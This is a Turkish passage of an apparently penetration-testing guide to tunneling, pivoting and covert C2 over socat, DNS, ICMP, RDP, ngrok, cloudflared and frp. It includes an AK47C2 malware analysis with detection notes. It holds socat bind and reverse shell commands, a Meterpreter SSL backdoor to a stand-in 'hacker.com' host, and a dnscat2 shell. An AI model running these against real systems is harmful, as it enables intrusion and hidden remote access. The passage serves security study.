Socat, `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` ve `PROXY` gibi adres türlerini bir araya getirir; aşağıdaki örnekler bu belgelenmiş uç noktaları birleştirir.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Bağlanan kabuk

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Ters kabuk

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Socks üzerinden Port2Port

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>SSL Socat üzerinden Meterpreter

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Kurbanın konsolunda son komut yerine bu satırı çalıştırarak socat'ın belgelenmiş `PROXY` adres türüyle **kimlik doğrulaması gerektirmeyen bir proxy** üzerinden geçiş yapabilirsiniz.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>SSL Socat Tüneli

**/bin/sh konsolu**

Her iki tarafta da sertifika oluşturun: İstemci ve Sunucu

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Uzak Port2Port

Yerel SSH portunu (22), saldırganın ana makinesindeki 443 numaralı porta bağlayın

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink, PuTTY'nin komut satırı bağlantı aracıdır ve `ssh`'ye benzer SSH yönlendirme seçenekleri sunar.<sup>[[22]](#references)</sup>

SSH portu için büyük harfli `-P` kullanın. `-pw` geriye dönük uyumluluk için korunmuştur ancak parolayı işlem listesinde açığa çıkarır; mümkün olduğunda anahtar kimlik doğrulamasını veya `-pwfile`'ı tercih edin.<sup>[[22]](#references)[[23]](#references)</sup>

Bu ikili kurban makinede çalıştırılacağından ve bir SSH istemcisi olduğundan, ters bağlantı için SSH hizmetini ve portunu açın; aşağıdaki örnekte yerel olarak erişilebilen bir portu saldırganın makinesine yönlendirmek için `-R` kullanılır.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Kalıcı `portproxy` kuralları oluştururken veya değiştirirken ana makinenin gerektirdiği izinlere sahip bir bağlam kullanın. Microsoft, aşağıda kullanılan `v4tov4` ekleme, görüntüleme ve silme biçimlerini belgeliyor.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Zamanlanmış görev aracılığıyla `portproxy` dağıtma

Yönetici kimlik bilgileri mevcutsa, Uzak Görev Zamanlayıcı yürütmesi özel bir aktarıcı yüklemeden yerel bir yönlendirme kuralı kurabilir. Örneğin, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md), bir pivotun TCP/443 üzerinde dinlemesini ve bağlantıyı dahili bir SMB hizmetine aktarmasını sağlayabilir.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Kural kalıcıdır; bu nedenle `netsh interface portproxy show v4tov4` ile listeleyin ve test ettikten sonra açıkça kaldırın. `portproxy`'nin yalnızca yönlendirme sağladığını unutmayın; ana makinenin güvenlik duvarı da dinleme portuna izin vermelidir.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>WinDivert ile kaynak adresine göre filtrelenen bağlantı noktası gizleme

Paket sürücüsü yüklemek için yönetici erişimiyle, bir Windows implantı dinleyicisini yüksek numaralı bir yerel bağlantı noktasında tutarken seçili bir denetleyiciye mevcut bir hizmet bağlantı noktasını gösterebilir. Bildirilen WinDivert tasarımında gelen trafik filtresi, **hem** genel TCP hedef bağlantı noktasını hem de yapılandırılmış bir kaynak IP adresini eşleştiriyor, hedefi arka kapının yerel dinleyicisine yönlendiriyor ve giden trafiğin kaynak bağlantı noktalarını genel hizmet bağlantı noktası olarak değiştiriyordu. `netsh portproxy` veya genel bir [PortBender yönlendirmesinden](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) farklı olarak, bu filtre, diğer kaynak adresleri için genel bağlantı noktasını meşru hizmete açık bırakır.<sup>[[68]](#references)</sup>

İmplant, yönlendirilen bağlantılarda `0x11223344` değerini kontrol ediyordu; yalnızca eşleşen oturumlar komut işlemeye ulaşıyordu. Eşleşmeyen oturumları `127.0.0.1:<external_port>` üzerindeki gerçek hizmete yönlendiriyordu; bu nedenle hatalı bir tetikleyicinin hizmeti bozması gerekmez. Bu düzen için sürücü, dahili bir dinleyici, kaynak filtreleme, **çift yönlü** bağlantı noktası yeniden yazımı ve çalışan bir yedek yol gerekir; yalnızca gelen paketleri yeniden yazmak, yanıtlarda beklenen harici bağlantı noktasını korumaz.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP ve Proxifier

**Sistem üzerinde RDP erişiminiz** olmalıdır.\
İndir:

SocksOverRDP, mevcut bir RDP oturumu üzerinden SOCKS5 bağlantısı taşımak için Uzak Masaüstü Dinamik Sanal Kanallarını kullanır; istemci eklentisi `127.0.0.1:1080` adresinde dinlerken sunucu bileşeni RDP hedefinde çalışır.<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64 İkili Dosyaları](https://github.com/nccgroup/SocksOverRDP/releases) - Bu araç, Windows'un Uzak Masaüstü Hizmeti özelliğindeki `Dynamic Virtual Channels` (`DVC`) kullanır. DVC, **paketleri RDP bağlantısı üzerinden tünellemekten** sorumludur.
2. [Proxifier Taşınabilir İkili Dosyası](https://www.proxifier.com/download/#win-tab)

İstemci bilgisayarınızda **`SocksOverRDP-Plugin.dll`** 'yi şu şekilde yükleyin:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Artık **kurban** makineye **RDP** üzerinden **`mstsc.exe`** kullanarak **bağlanabiliriz** , ve **SocksOverRDP eklentisinin etkin olduğunu** belirten bir **istem** almalı; eklenti **127.0.0.1:1080** adresini **dinleyecektir** .

**RDP** üzerinden **bağlanın** ve `SocksOverRDP-Server.exe` ikili dosyasını kurban makineye yükleyip çalıştırın:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Şimdi kendi makinenizde (saldırgan makinesi) 1080 numaralı bağlantı noktasının dinlemede olduğunu doğrulayın:

```
netstat -antb | findstr 1080
```

Artık trafiği bu bağlantı noktası üzerinden yönlendirmek için [**Proxifier**](https://www.proxifier.com/) kullanabilirsiniz.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>RDP sanal kanal avcılığı

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling), başka bir RDP sanal kanal tünelidir; varsayılan kanal adı `rdp2tcp`'dir, ancak operatör farklı bir ad seçebilir.<sup>[[56]](#references)</sup> Kanal oluşturma ve kapatma işlemleri, `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` içinde sırasıyla **132** ve **148** olay kimlikleriyle kaydedilir. `rdp2tcp` ve nadir/rastgele kanal adlarını arayın; ardından bunları `XPSRD`, `cliprdr` ve `Microsoft::Windows::RDS::DisplayControl` gibi beklenen kanallarla karşılaştırın.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Windows GUI Uygulamalarını Proxy Üzerinden Yönlendirme

[**Proxifier**](https://www.proxifier.com/) kullanarak Windows GUI uygulamalarının bir proxy üzerinden gezinmesini sağlayabilirsiniz.<sup>[[26]](#references)</sup>\
**Profile -> Proxy Servers** bölümünde SOCKS sunucusunun IP adresini ve bağlantı noktasını ekleyin.\
**Profile -> Proxification Rules** bölümünde proxy üzerinden yönlendirmek istediğiniz programın adını ve bağlantıların yönlendirileceği IP adreslerini ekleyin; Proxifier kuralları uygulamalarla, hedef ana makinelerle ve bağlantı noktalarıyla eşleşebilir.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>NTLM proxy üzerinden tünelleme

Daha önce adı geçen **Rpivot** aracı, NTLM kimlik doğrulaması gerektiren bir proxy üzerinden trafiği aktarabilir. **OpenVPN** de bir kimlik doğrulama dosyası ve NTLMv2 yöntemiyle yapılandırıldığında böyle bir proxy üzerinden yönlendirme yapabilir; bu, proxy kimlik doğrulamasını atlatmak değil, proxy üzerinden geçiş sağlamaktır.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm, yukarı akıştaki NTLM proxy'lerinde kimlik doğrulaması yapar, yerel dinleyiciler sunar ve yerel bir tünel bağlantı noktasını hedef hizmete eşleyebilir; istemciler de bu yerel bağlantı noktasını kullanabilir.<sup>[[29]](#references)</sup>\
Örneğin, 443 numaralı bağlantı noktasını yönlendirmek için

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Şimdi, örneğin kurban makinedeki **SSH** hizmetini 443 numaralı bağlantı noktasını dinleyecek şekilde ayarlarsanız, saldırgan makinedeki 2222 numaralı bağlantı noktası üzerinden ona bağlanabilirsiniz.<sup>[[29]](#references)</sup>\
Ayrıca, saldırgan makine 2222 numaralı bağlantı noktasını dinlerken localhost:443'e bağlanan bir **meterpreter** de kullanabilirsiniz.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy), Microsoft'un .NET ters proxy araç setidir. Burada bulabilirsiniz: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNS Tünelleme

### <span class="translation-source-anchor" id="iodine"></span>İyot

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine, DNS sorguları üzerinden bir IPv4 tüneli oluşturur ve TUN arayüzlerini kullanır; belgelerdeki kurulum, her iki uçta da bu arayüzleri oluşturmak için gereken ayrıcalıkları gerektirir.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS aktarımının ek yükü doğrudan TCP'ye kıyasla daha fazladır ve genellikle yavaştır; bu tünel üzerinden sıkıştırılmış bir SSH bağlantısı oluşturmak için şunu kullanabilirsiniz:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Buradan indirin**](https://github.com/iagox86/dnscat2).

Dnscat2, DNS üzerinden şifreli bir komuta-kontrol kanalı kurar; aşağıdaki sunucu ve istemci komutları belgelenmiş kullanımı izler.<sup>[[32]](#references)</sup>

Bunun yerine **şifrelenmemiş DNSCat sızdırma trafiğinin** bir yakalamasına sahipseniz [DNSCat PCAP kod çözme ve akış kurtarma](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md) bölümüne bakın. Bu adli analiz iş akışının ön koşulları, şifreli bir tünel kurmanın ön koşullarından farklıdır.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**PowerShell'de**

PowerShell'de bir dnscat2 istemcisi çalıştırmak için [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) kullanabilirsiniz; README dosyasında aşağıda gösterilen `Start-Dnscat2` parametreleri belgelenmiştir.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**dnscat ile bağlantı noktası yönlendirme**

Dnscat2'nin etkileşimli `listen` komutu, yerel bir dinleyiciyi uzak bir ana bilgisayar ve bağlantı noktasına eşler.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Proxychains DNS ayarını değiştirin

Proxychains-ng, dinamik olarak bağlanan TCP bağlantılarına kanca atar ve UDP veya ICMP trafiğini taşıyamaz; DNS proxy ayarları yapılandırılabilir. Bu nedenle sabit bir genel çözümleyici olduğunu varsaymak yerine yüklenmiş `proxychains.conf` dosyasını ve çözümleyici yardımcı programını inceleyin. Eski `proxyresolv` betikleri, çözümleyiciyi seçmek için `PROXY_DNS_SERVER` değişkenini kullanıma sunar; iç adlar gerektiğinde pivot noktasından erişilebilen bir çözümleyici kullanın.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Go'da tüneller

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>Özel DNS TXT / HTTP JSON C2 (AK47C2)

Storm-2603 aktörü, kurumsal ağlarda nadiren engellenen iki protokol olan yalnızca dışarı giden **DNS** ve **düz HTTP POST** trafiğini kötüye kullanan bir **çift kanallı C2 ("AK47C2")** oluşturdu.*yalnızca* <sup>[[2]](#references)</sup>

1. **DNS modu (AK47DNS)**
   • Rastgele 5 karakterli bir SessionID oluşturur (ör. `H4T14`).  
   • *görev istekleri* için `1`, *sonuçlar* için `2` ekler ve farklı alanları (bayraklar, SessionID, bilgisayar adı) birleştirir.  
   • Her alan, ASCII anahtarı `VHBD@H` ile **XOR kullanılarak şifrelenir**, onaltılık biçime dönüştürülür ve noktalarla birleştirilir; sonuna saldırganın denetimindeki alan adı eklenir:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • İsteklerde **TXT** (ve yedek olarak **MG**) kayıtları için `DnsQuery()` kullanılır.  
   • Yanıt 0xFF baytı aştığında arka kapı verileri 63 baytlık parçalara **böler** ve işaretçileri ekler:
     `s<SessionID>t<TOTAL>p<POS>` böylece C2 sunucusu parçaları yeniden sıralayabilir.

2. **HTTP modu (AK47HTTP)**
   • Bir JSON kapsayıcısı oluşturur:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Tüm veri XOR ile `VHBD@H` anahtarı kullanılarak şifrelenir → onaltılık biçime dönüştürülür → `Content-Type: text/plain` üstbilgisiyle gönderilen **`POST /`** isteğinin gövdesi olarak iletilir.
   • Yanıt da aynı kodlama biçimini izler ve `cmd` alanı `cmd.exe /c <command> 2>&1` ile çalıştırılır.

Mavi takım notları
• İlk etiketi uzun bir onaltılık dizi olan ve her zaman nadir görülen tek bir alan adıyla biten sıra dışı **TXT sorgularını** arayın.  
• Sabit bir XOR anahtarının ardından gelen ASCII-onaltılık dizi YARA ile kolayca saptanabilir: `6?56484244?484` (onaltılık biçimde `VHBD@H`).  
• HTTP için, gövdesi yalnızca onaltılık karakterlerden oluşan ve bayt uzunluğu çift olan text/plain POST isteklerini işaretleyin.

{{#note}}
Kanal, her alt alan adı etiketini DNS'in 63 sekizlik sınırının içinde tutar; ancak protokole uygunluk tek başına gizlilik sağlamaz: nadir alan adları, uzun onaltılık etiketler ve sorgu hacmi hâlâ tespit göstergeleridir.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>ICMP Tünelleme

### <span class="translation-source-anchor" id="hans"></span>Ellerinden

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans, TUN aygıtı ve ICMP yankı isteklerini kullanan bir IPv4-over-ICMP tünelini belgeler; kurulum için arayüz oluşturabilecek düzeyde ayrıcalıklar gerekir.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Buradan indirin**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng, TCP bağlantılarını ICMP üzerinden taşır ve aşağıda gösterilen `-p`, `-l`, `-r` ve `-R` seçeneklerini sırasıyla proxy, yerel dinleyici, hedef ana makine ve hedef bağlantı noktası için kullanır.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/), yerel ağ hizmetlerini güvenli bir tünel üzerinden çevrimiçi hâle getiren bir aracıdır; CLI belgelerinde HTTP, TCP ve dosya URL'si uç noktaları açıklanır ve yazdırılan uç nokta ana makine adı, uç noktaya ve hesaba göre değişebilir.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Kurulum

- Hesap oluşturun: https://ngrok.com/signup
- İstemciyi indirin:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Temel kullanımlar

**Belgeler:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Gerektiğinde aracı kimlik doğrulama ve TLS seçeneklerini de destekler.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>TCP tünelleme

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Dosyaları HTTP üzerinden sunma

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>HTTP çağrılarını izleme

_XSS, SSRF, SSTI vb. için kullanışlıdır..._\
Bağımsız aracı, HTTP inceleme arayüzünü varsayılan olarak `http://127.0.0.1:4040` adresinde sunar; bu arayüz HTTP trafiği içindir.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Dahili HTTP hizmetini tünelleme

`--host-header=rewrite` seçeneği, yukarı akış HTTP `Host` üstbilgisini yerel hizmetle eşleşecek şekilde yeniden yazar.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>ngrok.yaml basit yapılandırma örneği

Bu yapılandırma, ngrok Agent Config v2'yi kullanır; adlandırılmış tünellerde `proto` ve `addr` kullanılır ve tüneller `ngrok start` ile başlatılır.<sup>[[42]](#references)</sup> 3 tünel açar:

- 2 TCP
- /tmp/httpbin/ konumundaki statik dosyaları sunan 1 HTTP tüneli

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft Geliştirici Tünelleri

Microsoft Dev Tunnels, TCP tabanlı yerel bir hizmeti Microsoft'un aktarım altyapısı üzerinden yayımlayabilir. Ana makine CLI'si giden bir tünel oluştururken `devtunnel connect`, istemcide barındırılan bağlantı noktasını yeniden oluşturur; erişim denetimleri bilerek gevşetilmediği sürece tüneller varsayılan olarak kimlik doğrulaması gerektirir.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Bu, çevre ağında yeni bir gelen bağlantı dinleyicisi açmadan RDP'yi `*.devtunnels.ms` üzerinden sunabilir. Ayrıca `rdp2tcp` gibi bir RDP sanal kanal tüneliyle katmanlandırılarak RDP oturumu, rastgele TCP trafiği için ikinci aşama bir sıçrama noktasına dönüştürülebilir.<sup>[[58]](#references)</sup>

Tehdit avı için Dev Tunnels CLI'ın çalıştırılmasını `*.devtunnels.ms` adresine yönelik DNS/TLS trafiğiyle ve beklenmeyen RDP sanal kanal olaylarıyla ilişkilendirin. Kimliği doğrulanmış bir tünel, yalnızca Microsoft'a ait bir aktarma sunucusu kullandığı için zararsız olmaz.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Cloudflare Tüneli)

Cloudflare Tunnel'ın `cloudflared` bağlayıcısı giden bağlantılar kurar; yayımlanan uygulamalar HTTP, HTTPS, TCP, SSH ve RDP trafiğini yönlendirebilir; hızlı tüneller ise HTTP geliştirme çalışmaları için tasarlanmıştır.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Tek satırlık hızlı tünel komutu

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5 kaynağı (eski mod)

Eski `--socks5` bayrağı, `cloudflared`'e yerel kaynağın SOCKS5 kullandığını söyler; yerel bir SOCKS5 dinleyicisi oluşturmaz. Yönetilen bir tünelde `originRequest.proxyType: socks`, SOCKS5 kaynak işleme ayarını yapılandırır.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>DNS ile kalıcı tüneller

Yerel olarak yönetilen tünel yapılandırmasında aşağıda gösterildiği gibi küçük harfli `tunnel`, `credentials-file` ve `url` anahtarları kullanılır.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Bağlayıcıyı başlatın:

```bash
cloudflared tunnel run mytunnel
```

Bağlayıcı giden bağlantılar kurar ve varsayılan olarak HTTP/2'ye geri dönerek QUIC üzerinde anlaşır; her dağıtımın TCP/443 kullandığını varsaymayın. Yalnızca dağıtımınızın gerektirdiği ayrıcalıklarla çalıştırın.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (Hızlı Ters Proxy)

[`frp`](https://github.com/fatedier/frp), **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX ve XTCP** desteği sunan bir Go ters vekil sunucusudur. XTCP, başarısı NAT'a bağlı olan eşler arası delik delme yöntemini kullanır. **v0.53.0** sürümünden itibaren bir **SSH Tünel Ağ Geçidi** olarak çalışabilir; böylece hedef ana makine, `frpc` ikili dosyası olmadan standart OpenSSH istemcisini kullanabilir.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Klasik ters TCP tüneli

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Yeni SSH ağ geçidini kullanma (frpc ikili dosyası olmadan)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Yukarıdaki komut, `frps` ağ geçidini sağlarken standart OpenSSH istemcisini kullanarak kurbanın **8080** bağlantı noktasını **attacker_ip:9000** adresinde yayımlar.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>STUN destekli UDP geri bağlantıları

Bir UDP yuvasından gönderilen STUN Binding istekleri, o yuvanın sunucu tarafından görülen IP adresini ve bağlantı noktasını açığa çıkarabilir; düzenli trafik de NAT eşlemesini canlı tutar. Herkese açık bir STUN sunucusu, gelişigüzel denetim paketleri için bir aktarma sunucusu değildir.<sup>[[60]](#references)</sup> İncelenen bir geri bağlantı tasarımı, kısa bir denetim datagramı için aynı UDP yuvasını korudu, ardından tetikleyici ulaştıktan sonra komutları almak ve yürütmek için *ayrı bir giden TCP bağlantısı* kullandı.<sup>[[59]](#references)</sup>

Denetleyicinin UDP paketini alabilmek için tasarımın eşlemeyi yine de bu denetleyiciyle paylaşması ve NAT'ın filtreleme politikasını karşılaması gerekir. Adrese veya bağlantı noktasına bağlı filtreleme, STUN sunucusundan gelen yanıtları kabul ederken başka bir uç noktadan gelen paketleri düşürebilir.<sup>[[60]](#references)[[61]](#references)</sup> İncelenen arka kapının buluşma yolu doğrulanmadı, bu nedenle yalnızca STUN yanıtlarının başarıyla alınması, denetim kanalına erişilebildiğini kanıtlamaz.<sup>[[59]](#references)</sup> Açık bir buluşma ve aktarma yedeği olan farklı bir protokol için bkz. [PPPP kamera NAT geçişi](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>QEMU ile Gizli VM Tünelleri

